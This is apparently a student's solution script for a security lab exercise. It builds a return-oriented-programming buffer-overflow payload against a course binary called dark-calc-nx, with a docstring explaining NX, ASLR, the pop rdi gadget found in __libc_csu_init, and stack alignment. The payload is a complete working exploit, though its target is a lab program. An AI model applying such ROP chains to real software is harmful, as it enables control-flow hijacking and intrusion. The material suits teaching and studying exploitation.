#!/usr/bin/env python3
"""Task 3: build the ROP payload for attack/dark-calc-nx.

Why ROP
-------
`dark-calc-nx` has no `init_fixed_stack`, so the stack is **non-executable**
(NX) and its address is **randomised** (ASLR): a payload like the one in
`payload_dark.py` cannot work.  The binary itself is a *non-PIE* executable
(`ET_EXEC`, always loaded at 0x400000), so every instruction of its `.text`
segment sits at a fixed address and can be reused as a *gadget*.

Gadgets
-------
`__libc_csu_init` (0x4019d0) ends with the classic pop sequence:

    0x401a2a:  5b        pop rbx
    0x401a2b:  5d        pop rbp
    0x401a2c:  41 5c     pop r12
    0x401a2e:  41 5d     pop r13
    0x401a30:  41 5e     pop r14
    0x401a32:  41 5f     pop r15
    0x401a34:  c3        ret

Decoding from the middle of `41 5f` gives `5f c3` = **pop rdi ; ret** at
0x401a33 (inside the range 0x4019d0-0x401ae3 suggested by the lab), and
0x401a34 is a plain `ret`.  Both are used below.

Chain
-----
`input()` has the same 16-byte buffer, so the overwritten return address is at
rbp+8; the rest of the payload is the ROP chain:

    pop rdi ; ret       -> %rdi = 4
    ret                 -> alignment gadget (see below)
    grade_eval          -> prints "Hope A will be your grade!"
    0                   -> never used, grade_eval's return address

Stack alignment
---------------
At `input()`'s `ret` the stack is 16-byte aligned.  A `call` would push 8
bytes, so a normal callee expects %rsp % 16 == 8 on entry.  If we jump
straight into `grade_eval` after `pop rdi ; ret`, %rsp % 16 == 0, which is
misaligned; glibc's `printf` may then die in an SSE instruction using an
aligned move (the lab warns about this).  Inserting one extra `ret` gadget
consumes 8 bytes and restores the ABI state (%rsp % 16 == 8 when
`grade_eval` is entered).

Payload layout (64 bytes):

    0x00..0x0f  "AAAAAAAAAAAAAAAA"  expression[16]
    0x10..0x17  "BBBBBBBB"          saved %rbp
    0x18..0x1f  0x401a33            return address -> pop rdi ; ret
    0x20..0x27  4                   value popped into %rdi
    0x28..0x2f  0x401a34            ret  (alignment gadget)
    0x30..0x37  0x401978            grade_eval
    0x38..0x3f  0                   grade_eval's return address
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

POP_RDI = 0x401A33             # pop rdi ; ret   (misaligned in __libc_csu_init)
RET = 0x401A34                 # ret
GRADE_EVAL = 0x401978          # void grade_eval(int grade)

payload = b"A" * 16            #  0..15  expression[16]
payload += b"B" * 8            # 16..23  saved %rbp
payload += p64(POP_RDI)        # 24..31  return address -> gadget
payload += p64(4)              # 32..39  %rdi = 4
payload += p64(RET)            # 40..47  alignment gadget
payload += p64(GRADE_EVAL)     # 48..55  grade_eval(4)
payload += p64(0)              # 56..63  its return address

sys.stdout.buffer.write(payload)
